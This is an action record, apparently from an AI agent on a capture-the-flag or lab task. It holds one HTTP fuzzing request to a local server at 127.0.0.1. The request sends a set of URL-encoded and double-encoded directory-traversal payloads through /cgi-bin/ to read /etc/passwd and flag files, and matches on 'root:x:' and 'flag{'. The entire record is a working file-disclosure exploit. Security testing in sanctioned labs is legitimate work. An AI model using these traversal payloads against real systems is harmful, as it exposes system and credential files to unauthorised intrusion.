# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"https":"no","max-requests":12,"packet":"GET /cgi-bin/{{params(path)}} HTTP/1.1\r\nHost: 127.0.0.1:32824\r\n\r\n","regexp-match":"root:x:|flag\\{|FLAG","timeout":10,"variables":{"extra":["/etc/passwd","/flag","/flag.txt"],"path":[".%2e/.%2e/.%2e/.%2e/etc/passwd",".%2e/.%2e/etc/passwd","%2e%2e/%2e%2e/%2e%2e/etc/passwd",".%252e/.%252e/.%252e/.%252e/etc/passwd",".%25%32%65/.%25%32%65/.%25%32%65/.%25%32%65/etc/passwd","test-cgi",""]}},"identifier":"cgibin_traversal"}
```

